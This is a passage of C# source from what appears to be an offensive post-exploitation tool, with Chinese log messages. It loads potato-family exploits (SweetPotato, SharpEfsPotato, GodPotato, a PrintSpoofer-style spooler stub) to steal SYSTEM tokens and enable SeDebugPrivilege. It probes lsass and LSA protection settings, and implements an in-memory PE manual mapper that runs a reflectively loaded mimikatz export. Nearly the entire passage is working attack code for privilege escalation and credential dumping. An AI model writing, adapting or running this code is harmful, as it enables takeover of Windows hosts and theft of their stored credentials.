                if (job.SweetPotato == null && job.SweetPotatoBytes != null && job.SweetPotatoBytes.Length > 0)
                {
                    job.SweetPotato = Assembly.Load(job.SweetPotatoBytes);
                }
                if (job.SweetPotato == null)
                {
                    job.Append("[!] SweetPotato 模块不可用\n");
                    return IntPtr.Zero;
                }
                Type apiT = job.SweetPotato.GetType("SweetPotato.PotatoAPI", true);
                Guid clsid = new Guid("4991D34B-80A1-4291-83B6-3328366B9097");
                IntPtr raw = IntPtr.Zero;
                for (int mode = 0; mode < 2 && raw == IntPtr.Zero; mode++)
                {
                    bool fakeWinRM = mode == 1;
                    object api = Activator.CreateInstance(apiT, new object[] { clsid, (ushort)6666, fakeWinRM });
                    try
                    {
                        bool ok = (bool)apiT.GetMethod("TriggerDCOM").Invoke(api, null);
                        job.Append("[*] SweetPotato(" + (fakeWinRM ? "BITS/WinRM" : "DCOM") + ") Trigger=" + ok + "\n");
                    }
                    catch (Exception e)
                    {
                        job.Append("[!] SweetPotato trigger: " + RootMessage(e) + "\n");
                    }
                    raw = (IntPtr)apiT.GetProperty("Token").GetValue(api, null);
                }
                if (raw == IntPtr.Zero)
                {
                    job.Append("[!] SweetPotato: 没有拿到令牌\n");
                    return IntPtr.Zero;
                }
                IntPtr dup;
                if (!DuplicateTokenEx(raw, TOKEN_ALL_ACCESS, IntPtr.Zero,
                        SECURITY_IMPERSONATION, TOKEN_IMPERSONATION, out dup))
                {
                    job.Append("[!] SweetPotato DuplicateTokenEx 失败: " + Marshal.GetLastWin32Error() + "\n");
                    return IntPtr.Zero;
                }
                int lastError;
                EnablePrivilege(dup, "SeDebugPrivilege", out lastError);
                job.Append("[*] SweetPotato 令牌就绪: 0x" + dup.ToInt64().ToString("x") + "\n");
                return dup;
            }
            catch (Exception e)
            {
                job.Append("[!] SweetPotato: " + RootMessage(e) + "\n");
                return IntPtr.Zero;
            }
        }

        /** GslnRprn.dll（PrintSpoofer 的 MS-RPRN Opnum 65 桩）手工映射后调用，进程内拿 SYSTEM 令牌。 */
        private static IntPtr TrySpoolerNative(Job job)
        {
            try
            {
                if (cachedRprnImage == IntPtr.Zero)
                {
                    if (job.RprnBytes == null || job.RprnBytes.Length == 0)
                    {
                        job.Append("[!] GslnRprn.dll bytes missing\n");
                        return IntPtr.Zero;
                    }
                    IntPtr image = MapImage(job.RprnBytes, job);
                    if (image == IntPtr.Zero)
                    {
                        return IntPtr.Zero;
                    }
                    if (IntPtr.Size == 8)
                    {
                        RegisterExceptionTable(image, job);
                    }
                    IntPtr entry = EntryPoint(image);
                    if (entry != IntPtr.Zero)
                    {
                        try
                        {
                            DllMainFn dm = (DllMainFn)Marshal.GetDelegateForFunctionPointer(entry, typeof(DllMainFn));
                            dm(image, 1, dllMainReserved);
                        }
                        catch (Exception)
                        {
                        }
                    }
                    cachedRprnImage = image;
                    job.Append("[*] GslnRprn 映射完成 @ 0x" + image.ToInt64().ToString("x") + "\n");
                }
                IntPtr fn = FindExport(cachedRprnImage, "GslSpoolerToken");
                if (fn == IntPtr.Zero)
                {
                    job.Append("[!] export GslSpoolerToken not found\n");
                    return IntPtr.Zero;
                }
                SpoolerTokenFn call = (SpoolerTokenFn)Marshal.GetDelegateForFunctionPointer(fn, typeof(SpoolerTokenFn));
                IntPtr raw = call();
                job.Append("[*] spooler(native) token: 0x" + raw.ToInt64().ToString("x") + "\n");
                if (raw == IntPtr.Zero)
                {
                    return IntPtr.Zero;
                }
                IntPtr dup;
                if (!DuplicateTokenEx(raw, TOKEN_ALL_ACCESS, IntPtr.Zero,
                        SECURITY_IMPERSONATION, TOKEN_IMPERSONATION, out dup))
                {
                    job.Append("[!] spooler DuplicateTokenEx 失败: " + Marshal.GetLastWin32Error() + "\n");
                    return IntPtr.Zero;
                }
                int lastError;
                EnablePrivilege(dup, "SeDebugPrivilege", out lastError);
                return dup;
            }
            catch (Exception e)
            {
                job.Append("[!] spooler(native): " + RootMessage(e) + "\n");
                return IntPtr.Zero;
            }
        }

        private static IntPtr TryEfsToken(Job job, string methodName)
        {
            Assembly asm = job.Efs;
            if (asm == null && job.EfsBytes != null && job.EfsBytes.Length > 0)
            {
                try
                {
                    asm = Assembly.Load(job.EfsBytes);
                    job.Append("[*] SharpEfsPotato: 由内联字节加载成功 (" + job.EfsBytes.Length + " 字节)\n");
                }
                catch (Exception le)
                {
                    job.Append("[!] SharpEfsPotato 加载失败: " + le.GetType().Name + ": " + le.Message + "\n");
                }
            }
            if (asm == null)
            {
                job.Append("[!] SharpEfsPotato 模块不可用\n");
                return IntPtr.Zero;
            }
            IntPtr raw;
            try
            {
                Type t = asm.GetType("SharpEfsPotatoNs.GslInProc", true);
                MethodInfo m = t.GetMethod(methodName, BindingFlags.Public | BindingFlags.Static);
                object r = m.Invoke(null, null);
                raw = (r is IntPtr) ? (IntPtr)r : IntPtr.Zero;
                try
                {
                    FieldInfo ch = t.GetField("LastChannel", BindingFlags.Public | BindingFlags.Static);
                    if (ch != null) job.Append("[*] EFS 命中通道: " + ch.GetValue(null) + "\n");
                }
                catch (Exception)
                {
                }
            }
            catch (Exception e)
            {
                job.Append("[!] SharpEfsPotato: " + RootMessage(e) + "\n");
                return IntPtr.Zero;
            }
            if (raw == IntPtr.Zero)
            {
                job.Append("[!] SharpEfsPotato: 没有拦截到 SYSTEM 认证\n");
                return IntPtr.Zero;
            }
            IntPtr dup;
            if (!DuplicateTokenEx(raw, TOKEN_ALL_ACCESS, IntPtr.Zero,
                    SECURITY_IMPERSONATION, TOKEN_IMPERSONATION, out dup))
            {
                job.Append("[!] EFS DuplicateTokenEx 失败: " + Marshal.GetLastWin32Error() + "\n");
                return IntPtr.Zero;
            }
            int lastError;
            if (EnablePrivilege(dup, "SeDebugPrivilege", out lastError))
            {
                job.Append("[*] SeDebugPrivilege enabled (EFS token)\n");
            }
            job.Append("[*] EFS 令牌就绪: 0x" + dup.ToInt64().ToString("x") + "\n");
            return dup;
        }

        private static IntPtr TryGodPotatoToken(Job job)
        {
            if (job.GodPotato == null)
            {
                job.Append("[!] GodPotato 模块未加载\n");
                return IntPtr.Zero;
            }

            Type ctxType;
            Type trigType;
            try
            {
                ctxType = job.GodPotato.GetType("GodPotato.NativeAPI.GodPotatoContext", true);
                trigType = job.GodPotato.GetType("GodPotato.NativeAPI.GodPotatoUnmarshalTrigger", true);
            }
            catch (Exception e)
            {
                job.Append("[!] GodPotato 类型: " + RootMessage(e) + "\n");
                return IntPtr.Zero;
            }

            object ctx = null;
            try
            {
                ctx = Activator.CreateInstance(ctxType, new object[] { TextWriter.Null, Guid.NewGuid().ToString() });
                ctxType.GetMethod("HookRPC", new Type[0]).Invoke(ctx, null);
                ctxType.GetMethod("Start", new Type[0]).Invoke(ctx, null);

                object trig = Activator.CreateInstance(trigType, new object[] { ctx });
                try
                {
                    trigType.GetMethod("Trigger", new Type[0]).Invoke(trig, null);
                }
                catch (Exception e)
                {
                    job.Append("[!] trigger: " + RootMessage(e) + "\n");
                }

                // 管道线程是异步写 systemIdentity 的, 官方 Program.Main 也是 Trigger 后立刻 GetToken
                MethodInfo getToken = ctxType.GetMethod("GetToken", new Type[0]);
                object identityObj = null;
                DateTime deadline = DateTime.UtcNow.AddSeconds(15);
                while (identityObj == null)
                {
                    identityObj = getToken.Invoke(ctx, null);
                    if (identityObj != null || DateTime.UtcNow > deadline)
                    {
                        break;
                    }
                    Thread.Sleep(100);
                }
                WindowsIdentity wid = identityObj as WindowsIdentity;
                if (wid == null)
                {
                    job.Append("[!] 没有拿到 SYSTEM 令牌 (ImpersonateNamedPipeClient / 管道客户端未连接)\n");
                    return IntPtr.Zero;
                }
                job.Append("[*] token user: " + SafeName(wid) + "\n");
                job.Append("[*] token type: " + SafeTokenType(wid) + "\n");
                try
                {
                    job.Append("[*] impersonation level: " + wid.ImpersonationLevel + "\n");
                }
                catch (Exception)
                {
                }
                try
                {
                    if (wid.User != null)
                    {
                        string sid = wid.User.Value;
                        job.Append("[*] token SID: " + sid + "\n");
                        if (!"S-1-5-18".Equals(sid))
                        {
                            job.Append("[!] 不是 SYSTEM 令牌, SeDebug 可能拿不到\n");
                        }
                    }
                }
                catch (Exception)
                {
                }

                IntPtr dup;
                if (!DuplicateTokenEx(wid.Token, TOKEN_ALL_ACCESS, IntPtr.Zero,
                        SECURITY_IMPERSONATION, TOKEN_IMPERSONATION, out dup))
                {
                    job.Append("[!] DuplicateTokenEx 失败: " + Marshal.GetLastWin32Error() + "\n");
                    return IntPtr.Zero;
                }
                int lastError;
                if (EnablePrivilege(dup, "SeDebugPrivilege", out lastError))
                {
                    job.Append("[*] SeDebugPrivilege enabled\n");
                }
                else
                {
                    // 1300 = ERROR_NOT_ALL_ASSIGNED: 这个令牌里没有该特权（多半是过滤令牌）。
                    // 不影响继续: SID 是 SYSTEM 时 lsass 的 DACL 本来就给全权，OpenProcess 走 DACL 即可。
                    job.Append("[!] 令牌上启用 SeDebugPrivilege 失败: " + lastError
                            + " (1300 = 令牌里没有该特权；SYSTEM 仍在 lsass DACL 白名单里，"
                            + "继续尝试，若 sekurlsa 报拒绝访问再换「起进程注入」)\n");
                }
                return dup;
            }
            catch (Exception e)
            {
                job.Append("[!] GodPotato: " + RootMessage(e) + "\n");
                return IntPtr.Zero;
            }
            finally
            {
                if (ctx != null)
                {
                    try
                    {
                        ctxType.GetMethod("Stop", new Type[0]).Invoke(ctx, null);
                    }
                    catch (Exception)
                    {
                    }
                    try
                    {
                        ctxType.GetMethod("Restore", new Type[0]).Invoke(ctx, null);
                    }
                    catch (Exception)
                    {
                    }
                }
            }
        }

        private static string SafeName(WindowsIdentity wid)
        {
            try
            {
                return wid.Name;
            }
            catch (Exception)
            {
                return "?";
            }
        }

        private static string SafeTokenType(WindowsIdentity wid)
        {
            try
            {
                return wid.Token.ToString();
            }
            catch (Exception)
            {
                return "?";
            }
        }

        private static string RootMessage(Exception e)
        {
            Exception cur = e;
            while (cur.InnerException != null)
            {
                cur = cur.InnerException;
            }
            return cur.GetType().Name + ": " + cur.Message;
        }

        // ------------------------------------------------------------------
        // map + export call
        // ------------------------------------------------------------------


        // ------------------------------------------------------------------
        // LSA 保护 (RunAsPPL / Credential Guard) 检测与回退
        // ------------------------------------------------------------------

        private static int ReadRegDword(string subKey, string name)
        {
            try
            {
                using (RegistryKey k = Registry.LocalMachine.OpenSubKey(subKey))
                {
                    if (k == null) return -1;
                    object v = k.GetValue(name);
                    if (v == null) return -1;
                    return Convert.ToInt32(v);
                }
            }
            catch (Exception)
            {
                return -1;
            }
        }

        /** @return 人类可读状态；protectedLsa=true 表示读 lsass 很可能被拦。 */
        private static string LsaGuardStatus(Job job, out bool protectedLsa)
        {
            protectedLsa = false;
            int ppl = ReadRegDword(@"SYSTEM\CurrentControlSet\Control\Lsa", "RunAsPPL");
            int pplBoot = ReadRegDword(@"SYSTEM\CurrentControlSet\Control\Lsa", "RunAsPPLBoot");
            int cfg = ReadRegDword(@"SYSTEM\CurrentControlSet\Control\Lsa", "LsaCfgFlags");
            int cg = ReadRegDword(@"SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\CredentialGuard", "Enabled");
            int hvci = ReadRegDword(@"SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\HypervisorEnforcedCodeIntegrity", "Enabled");
            int pid = 0;
            try
            {
                System.Diagnostics.Process[] ps = System.Diagnostics.Process.GetProcessesByName("lsass");
                if (ps.Length > 0) pid = ps[0].Id;
            }
            catch (Exception)
            {
            }
            int openErr = -1;
            if (pid > 0)
            {
                IntPtr h = OpenProcess(0x10u | 0x400u, false, pid); // VM_READ | QUERY_INFORMATION
                if (h == IntPtr.Zero)
                {
                    openErr = Marshal.GetLastWin32Error();
                }
                else
                {
                    CloseHandle(h);
                }
            }
            bool regProtected = ppl == 1 || pplBoot == 1 || cfg > 0 || cg == 1;
            // 已是 SYSTEM 时还打不开 lsass（错误 5），基本可判定 PPL/CG 生效
            bool runtimeBlocked = openErr == 5;
            protectedLsa = regProtected || runtimeBlocked;

            StringBuilder sb = new StringBuilder();
            sb.AppendLine("[*] LSA 保护: RunAsPPL=" + (ppl < 0 ? "(无)" : ppl.ToString())
                    + " RunAsPPLBoot=" + (pplBoot < 0 ? "(无)" : pplBoot.ToString())
                    + " LsaCfgFlags=" + (cfg < 0 ? "(无)" : cfg.ToString()));
            sb.AppendLine("[*] 虚拟化: CredentialGuard=" + (cg < 0 ? "(无)" : cg.ToString())
                    + " HVCI=" + (hvci < 0 ? "(无)" : hvci.ToString()));
            sb.AppendLine("[*] lsass 打开测试: " + (pid == 0 ? "未找到进程" : openErr < 0 ? "成功" : "失败 err=" + openErr));
            return sb.ToString();
        }

        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate int BofGoCallback(IntPtr data, int len);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate int EntryPointFn(IntPtr args, UIntPtr size, BofGoCallback cb);

        private sealed class EntrySink
        {
            public Job Job;
            public int Callback(IntPtr data, int len)
            {
                if (len > 0)
                {
                    byte[] b = new byte[len];
                    Marshal.Copy(data, b, 0, len);
                    Job.Append(Encoding.Default.GetString(b));
                }
                return 0;
            }
        }

        private static void RunEntrypoint(Job job, IntPtr fn, string command)
        {
            EntrySink sink = new EntrySink();
            sink.Job = job;
            BofGoCallback cb = new BofGoCallback(sink.Callback);
            keepEntryDelegates.Add(cb);
            byte[] ansi = Encoding.Default.GetBytes(command);
            IntPtr pa = Marshal.AllocHGlobal(ansi.Length + 1);
            Marshal.Copy(ansi, 0, pa, ansi.Length);
            Marshal.WriteByte(pa, ansi.Length, 0);
            try
            {
                job.Append("[*] 调用 entrypoint: " + command + "\n");
                EntryPointFn entry = (EntryPointFn)Marshal.GetDelegateForFunctionPointer(fn, typeof(EntryPointFn));
                int rc = entry(pa, (UIntPtr)(uint)ansi.Length, cb);
                job.Append("[*] entrypoint 返回: " + rc + "\n");
            }
            finally
            {
                Marshal.FreeHGlobal(pa);
            }
        }

        private static readonly System.Collections.Generic.List<Delegate> keepEntryDelegates =
                new System.Collections.Generic.List<Delegate>();

        private static void RunMapped(Job job, byte[] dll, string command)
        {
            IntPtr image;
            // 只在映射阶段加锁: 导出调用不持锁, 万一工作线程在执行中被结束,
            // 也不会把锁永远卡死 (后续任务/轮询还要用)。
            lock (MapLock)
            {
                image = EnsureImage(dll, job);
            }
            if (image == IntPtr.Zero)
            {
                job.Append("[!] manual map failed: " + Marshal.GetLastWin32Error() + "\n");
                return;
            }

            IntPtr fn = FindExport(image, "powershell_reflective_mimikatz");
            if (fn == IntPtr.Zero)
            {
                IntPtr fnEntry = FindExport(image, "entrypoint");
                if (fnEntry != IntPtr.Zero)
                {
                    RunEntrypoint(job, fnEntry, command);
                    return;
                }
                job.Append("[!] export powershell_reflective_mimikatz / entrypoint not found\n");
                return;
            }
            job.Append("[*] export powershell_reflective_mimikatz @ 0x" + fn.ToInt64().ToString("x")
                    + " (image 0x" + image.ToInt64().ToString("x") + ")\n");

            IntPtr pCommand = Marshal.StringToHGlobalUni(command);
            IntPtr pOut;
            ExportFn export = (ExportFn)Marshal.GetDelegateForFunctionPointer(fn, typeof(ExportFn));
            try
            {
                job.Append("[*] 调用导出: " + command + "\n");
                pOut = export(pCommand);
                job.Append("[*] 导出返回: 0x" + pOut.ToInt64().ToString("x") + "\n");
            }
            catch (Exception e)
            {
                job.Append("[!] 导出调用异常: " + e.GetType().Name + ": " + e.Message + "\n");
                // 兜底：手工映射的段保护判断出问题时（例如某个该可写的段被设成只读），
                // 整镜像 RWX 再试一次，能直接跑通。
                uint old;
                uint imageSize = ImageSize(image);
                if (imageSize > 0
                        && VirtualProtect(image, new UIntPtr(imageSize), PAGE_EXECUTE_READWRITE, out old))
                {
                    job.Append("[*] 已将整镜像置为 RWX，重试一次\n");
                    try
                    {
                        pOut = export(pCommand);
                        job.Append("[*] 重试返回: 0x" + pOut.ToInt64().ToString("x") + "\n");
                    }
                    catch (Exception e2)
                    {
                        job.Append("[!] 重试仍然异常: " + e2.GetType().Name + ": " + e2.Message + "\n");
                        Marshal.FreeHGlobal(pCommand);
                        return;
                    }
                }
                else
                {
                    job.Append("[!] 整镜像 RWX 失败: " + Marshal.GetLastWin32Error() + "\n");
                    Marshal.FreeHGlobal(pCommand);
                    return;
                }
            }
            Marshal.FreeHGlobal(pCommand);

            if (pOut == IntPtr.Zero)
            {
                job.Append("[!] export returned null\n");
                return;
            }
            try
            {
                // 导出返回的缓冲区由 DLL 用 LocalAlloc 分配; 用 LocalSize 限定最多读多少,
                // 避免万一没有 NUL 结尾时一直扫到未映射页。
                int maxChars = 32 * 1024 * 1024;
                IntPtr allocSize = LocalSize(pOut);
                if (allocSize != IntPtr.Zero)
                {
                    long chars = allocSize.ToInt64() / 2;
                    if (chars > 0 && chars < maxChars)
                    {
                        maxChars = (int)chars;
                    }
                }
                string text = ReadUnicodeZ(pOut, maxChars);
                job.Append(text.Length == 0 ? "[!] empty output\n" : text + "\n");
            }
            catch (Exception e)
            {
                job.Append("[!] 读取输出异常: " + e.GetType().Name + ": " + e.Message + "\n");
            }
            finally
            {
                LocalFree(pOut);
            }
        }

        /**
         * 首次调用时手工映射 + 注册异常表 + DllMain(ATTACH); 之后复用同一份镜像。
         * 刻意不做 DllMain(DETACH)/VirtualFree。
         */
        private static IntPtr EnsureImage(byte[] dll, Job job)
        {
            if (cachedImage != IntPtr.Zero)
            {
                job.Append("[*] reuse mapped image at 0x" + cachedImage.ToInt64().ToString("x") + "\n");
                return cachedImage;
            }
            IntPtr image = MapImage(dll, job);
            if (image == IntPtr.Zero)
            {
                return IntPtr.Zero;
            }
            job.Append("[*] mapped " + dll.Length + " bytes at 0x" + image.ToInt64().ToString("x") + "\n");

            if (IntPtr.Size == 8)
            {
                RegisterExceptionTable(image, job);
            }

            IntPtr entry = EntryPoint(image);
            if (entry != IntPtr.Zero)
            {
                try
                {
                    job.Append("[*] DllMain(PROCESS_ATTACH) @ 0x" + entry.ToInt64().ToString("x") + "\n");
                    DllMainFn dllMain = (DllMainFn)Marshal.GetDelegateForFunctionPointer(entry, typeof(DllMainFn));
                    // CRT 在 PROCESS_ATTACH 分支会解引用 lpvReserved（真实加载器动态加载时传的是
                    // 非 NULL 指针）。以前传 IntPtr.Zero，mov rax,[r8] 直接空指针 -> AV。
                    if (dllMainReserved == IntPtr.Zero)
                    {
                        dllMainReserved = VirtualAlloc(IntPtr.Zero, new UIntPtr(64), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                    }
                    bool ok = dllMain(image, 1, dllMainReserved);
                    if (!ok)
                    {
                        job.Append("[!] DllMain(PROCESS_ATTACH) returned false\n");
                    }
                }
                catch (Exception e)
                {
                    job.Append("[!] DllMain: " + RootMessage(e) + "\n");
                }
            }
            cachedImage = image;
            return image;
        }

        /**
         * x64 手工映射必须显式把 .pdata 注册给运行时, 否则 RtlLookupFunctionEntry
         * 找不到本镜像的 unwind 信息: __try/__except 失效, 任何一次异常都会变成
         * 未处理异常 -> UnhandledExceptionFilter -> 宿主进程直接退出。
         */
        private static void RegisterExceptionTable(IntPtr image, Job job)
        {
            try
            {
                int nt = Marshal.ReadInt32(image, 0x3C);
                int opt = nt + 24;
                if (Marshal.ReadInt16(image, opt) != 0x20B)
                {
                    return;
                }
                int numDirs = Marshal.ReadInt32(image, opt + 108);
                if (numDirs < 4)
                {
                    job.Append("[!] 可选头没有异常目录\n");
                    return;
                }
                int dir = opt + 112 + 3 * 8;
                int exRva = Marshal.ReadInt32(image, dir);
                int exSize = Marshal.ReadInt32(image, dir + 4);
                if (exRva == 0 || exSize < 12)
                {
                    job.Append("[!] 镜像没有 .pdata\n");
                    return;
                }
                uint count = (uint)(exSize / 12);
                bool ok = RtlAddFunctionTable(Add(image, exRva), count, image);
                if (ok)
                {
                    job.Append("[*] 异常表已注册 (" + count + " 项)\n");
                }
                else
                {
                    job.Append("[!] RtlAddFunctionTable 失败: " + Marshal.GetLastWin32Error() + "\n");
                }
            }
            catch (Exception e)
            {
                job.Append("[!] 注册异常表: " + RootMessage(e) + "\n");
            }
        }

        // ------------------------------------------------------------------
        // PE manual map
        // ------------------------------------------------------------------

        private static IntPtr MapImage(byte[] dll, Job job)
        {
            if (dll.Length < 0x100)
            {
                return IntPtr.Zero;
            }
            if (R16(dll, 0) != 0x5A4D)
            {
                return IntPtr.Zero;
            }
            int nt = R32(dll, 0x3C);
            if (nt <= 0 || nt + 0x100 > dll.Length || R32(dll, nt) != 0x00004550)
            {
                return IntPtr.Zero;
            }
            int fileHdr = nt + 4;
            int numSections = R16(dll, fileHdr + 2);
            int optSize = R16(dll, fileHdr + 16);
            int opt = fileHdr + 20;
            int magic = R16(dll, opt);
            bool is64;
            if (magic == 0x20B)
            {
                is64 = true;
            }
            else if (magic == 0x10B)
            {
                is64 = false;
            }
            else
            {
                return IntPtr.Zero;
            }
            long preferred = is64 ? (long)R64(dll, opt + 24) : (long)RU32(dll, opt + 28);
            uint sizeOfImage = RU32(dll, opt + 56);
            uint sizeOfHeaders = RU32(dll, opt + 60);
            int dataDir = opt + (is64 ? 112 : 96);
            int numDirs = R32(dll, opt + (is64 ? 108 : 92));

            IntPtr baseAddr = VirtualAlloc(new IntPtr(preferred), new UIntPtr(sizeOfImage), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (baseAddr == IntPtr.Zero)
            {
                baseAddr = VirtualAlloc(IntPtr.Zero, new UIntPtr(sizeOfImage), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            }
            if (baseAddr == IntPtr.Zero)
            {
                return IntPtr.Zero;
            }
            job.Append("[*] alloc base=0x" + baseAddr.ToInt64().ToString("x")
                    + " preferred=0x" + preferred.ToString("x")
                    + " size=0x" + sizeOfImage.ToString("x") + "\n");

            // headers + sections
            Marshal.Copy(dll, 0, baseAddr, (int)sizeOfHeaders);
            int secTable = opt + optSize;
            int i;
            for (i = 0; i < numSections; i++)
            {
                int sh = secTable + i * 40;
                uint va = RU32(dll, sh + 12);
                uint rawSize = RU32(dll, sh + 16);
                uint rawPtr = RU32(dll, sh + 20);
                if (rawSize == 0 || rawPtr == 0)
                {
                    continue;
                }
                if (rawPtr + rawSize > dll.Length || va + rawSize > sizeOfImage)
                {
                    VirtualFree(baseAddr, UIntPtr.Zero, MEM_RELEASE);
                    return IntPtr.Zero;
                }
                Marshal.Copy(dll, (int)rawPtr, Add(baseAddr, va), (int)rawSize);
            }

            // relocations
            long delta = (long)baseAddr.ToInt64() - preferred;
            int relRva;
            int relSize;
            Dir(dll, dataDir, numDirs, 5, out relRva, out relSize);
            if (delta != 0 && relRva != 0 && relSize != 0)
            {
                if (!ApplyRelocations(baseAddr, relRva, relSize, delta))
                {
                    VirtualFree(baseAddr, UIntPtr.Zero, MEM_RELEASE);
                    return IntPtr.Zero;
                }
            }

            // imports
            int impRva;
            int impSize;
            Dir(dll, dataDir, numDirs, 1, out impRva, out impSize);
            if (impRva != 0 && !ResolveImports(baseAddr, impRva, is64))
            {
                VirtualFree(baseAddr, UIntPtr.Zero, MEM_RELEASE);
                return IntPtr.Zero;
            }

            // delay imports
            int dlyRva;
            int dlySize;
            Dir(dll, dataDir, numDirs, 13, out dlyRva, out dlySize);
            if (dlyRva != 0 && !ResolveDelayImports(baseAddr, dlyRva, is64, preferred))
            {
                VirtualFree(baseAddr, UIntPtr.Zero, MEM_RELEASE);
                return IntPtr.Zero;
            }

            // protections
            for (i = 0; i < numSections; i++)
            {
                int sh = secTable + i * 40;
                uint va = RU32(dll, sh + 12);
                uint vsize = RU32(dll, sh + 8);
                uint rawSize = RU32(dll, sh + 16);
                uint ch = RU32(dll, sh + 36);
                uint size = Math.Max(vsize, rawSize);
                if (size == 0)
                {
                    continue;
                }
                uint prot;
                if ((ch & 0x20000000) != 0)
                {
                    prot = ((ch & 0x80000000) != 0) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
                }
                else if ((ch & 0x80000000) != 0)
                {
                    prot = PAGE_READWRITE;
                }
                else
                {
                    prot = PAGE_READONLY;
                }
                uint old;
                bool protOk = VirtualProtect(Add(baseAddr, va), new UIntPtr(size), prot, out old);
                char[] nameChars = new char[8];
                int n;
                for (n = 0; n < 8; n++)
                {
                    byte b = Marshal.ReadByte(baseAddr, sh + n);
                    nameChars[n] = b == 0 ? ' ' : (char)b;
                }
                job.Append("[*] sec " + new string(nameChars).TrimEnd() + " va=0x" + va.ToString("x")
                        + " size=0x" + size.ToString("x") + " ch=0x" + ch.ToString("x")
                        + " prot=0x" + prot.ToString("x") + (protOk ? "" : " (VirtualProtect 失败)") + "\n");
            }

            return baseAddr;
        }

        private static uint ImageSize(IntPtr image)
        {
            try
            {
                int nt = Marshal.ReadInt32(image, 0x3C);
                int opt = nt + 24;
                int magic = Marshal.ReadInt16(image, opt);
                if (magic != 0x20B && magic != 0x10B)
                {
                    return 0;
                }
                return (uint)Marshal.ReadInt32(image, opt + 56);
            }
            catch (Exception)
            {
                return 0;
            }
        }

        private static IntPtr Add(IntPtr p, uint off)
        {
            return new IntPtr(p.ToInt64() + (long)off);
        }

        private static IntPtr Add(IntPtr p, int off)
        {
            return new IntPtr(p.ToInt64() + (long)off);
        }

        private static void Dir(byte[] dll, int dataDir, int numDirs, int index, out int rva, out int size)
        {
            rva = 0;
            size = 0;
            if (index >= numDirs || dataDir + index * 8 + 8 > dll.Length)
            {
                return;
            }
            rva = R32(dll, dataDir + index * 8);
            size = R32(dll, dataDir + index * 8 + 4);
        }

        private static bool ApplyRelocations(IntPtr baseAddr, int relRva, int relSize, long delta)
        {
            try
            {
                long p = baseAddr.ToInt64() + relRva;
                long end = p + relSize;
                while (p + 8 <= end)
                {
                    uint pageRva = (uint)Marshal.ReadInt32(new IntPtr(p));
                    int blockSize = Marshal.ReadInt32(new IntPtr(p), 4);
                    if (blockSize < 8)
                    {
                        break;
                    }
                    int count = (blockSize - 8) / 2;
                    int k;
                    for (k = 0; k < count; k++)
                    {
                        int raw = (int)(ushort)Marshal.ReadInt16(new IntPtr(p + 8), k * 2);
                        int type = raw >> 12;
                        int off = raw & 0xFFF;
                        IntPtr loc = new IntPtr(baseAddr.ToInt64() + pageRva + off);
                        if (type == 3) // HIGHLOW
                        {
                            uint v = (uint)Marshal.ReadInt32(loc);
                            v = (uint)((long)v + delta);
                            Marshal.WriteInt32(loc, (int)v);
                        }
                        else if (type == 10) // DIR64
                        {
                            long v = Marshal.ReadInt64(loc);
                            v += delta;
                            Marshal.WriteInt64(loc, v);
                        }
                        else if (type == 1) // HIGH
                        {
                            short v = Marshal.ReadInt16(loc, 6);
                            v = (short)(v + (short)((delta >> 16) & 0xFFFF));
                            Marshal.WriteInt16(loc, 6, v);
                        }
                        else if (type == 2) // LOW
                        {
                            short v = Marshal.ReadInt16(loc);
                            v = (short)(v + (short)(delta & 0xFFFF));
                            Marshal.WriteInt16(loc, v);
                        }
                    }
                    p += blockSize;
                }
                return true;
            }
            catch (Exception)
            {
                return false;
            }
        }

        private static bool ResolveImports(IntPtr baseAddr, int impRva, bool is64)
        {
            try
            {
                long desc = baseAddr.ToInt64() + impRva;
                while (true)
                {
                    int oft = Marshal.ReadInt32(new IntPtr(desc));
                    int nameRva = Marshal.ReadInt32(new IntPtr(desc), 12);
                    int ft = Marshal.ReadInt32(new IntPtr(desc), 16);
                    if (nameRva == 0)
                    {
                        return true;
                    }
                    string dllName = Marshal.PtrToStringAnsi(Add(baseAddr, nameRva));
                    IntPtr h = LoadLibraryA(dllName);
                    if (h == IntPtr.Zero)
                    {
                        return false;
                    }
                    int nameTable = oft != 0 ? oft : ft;
                    if (!ResolveThunks(baseAddr, h, nameTable, ft, is64))
                    {
                        return false;
                    }
                    desc += 20;
                }
            }
            catch (Exception)
            {
                return false;
            }
        }

        private static bool ResolveDelayImports(IntPtr baseAddr, int dlyRva, bool is64, long preferred)
        {
            try
            {
                long desc = baseAddr.ToInt64() + dlyRva;
                while (true)
                {
                    uint attrs = (uint)Marshal.ReadInt32(new IntPtr(desc));
                    int nameField = Marshal.ReadInt32(new IntPtr(desc), 4);
                    int modField = Marshal.ReadInt32(new IntPtr(desc), 8);
                    int iatField = Marshal.ReadInt32(new IntPtr(desc), 12);
                    int intField = Marshal.ReadInt32(new IntPtr(desc), 16);
                    if (nameField == 0)
                    {
                        return true;
                    }
                    int nameRva = nameField;
                    int modRva = modField;
                    int iatRva = iatField;
                    int intRva = intField;
                    if ((attrs & 1) == 0)
                    {
                        // 老式 VA 形式的描述符, 只有在按首选基址加载时才可信
                        nameRva = (int)(nameField - preferred);
                        modRva = modField != 0 ? (int)(modField - preferred) : 0;
                        iatRva = (int)(iatField - preferred);
                        intRva = intField != 0 ? (int)(intField - preferred) : 0;
                    }
                    string dllName = Marshal.PtrToStringAnsi(Add(baseAddr, nameRva));
                    IntPtr h = LoadLibraryA(dllName);
                    if (h == IntPtr.Zero)
                    {
                        return false;
                    }
                    int nameTable = intRva != 0 ? intRva : iatRva;
                    if (!ResolveThunks(baseAddr, h, nameTable, iatRva, is64))
                    {
                        return false;
                    }
                    if (modRva != 0)
                    {
                        Marshal.WriteIntPtr(Add(baseAddr, modRva), h);
                    }
                    desc += 32;
                }
            }
            catch (Exception)
            {
                return false;
            }
        }

        private static bool ResolveThunks(IntPtr baseAddr, IntPtr hModule, int nameTableRva, int iatRva, bool is64)
        {
            int step = is64 ? 8 : 4;
            int idx = 0;
            while (true)
            {
                long token;
                if (is64)
                {
                    token = Marshal.ReadInt64(Add(baseAddr, nameTableRva + idx * step));
                }
                else
                {
                    token = (uint)Marshal.ReadInt32(Add(baseAddr, nameTableRva + idx * step));
                }
                if (token == 0)
                {
                    return true;
                }
                IntPtr fn;
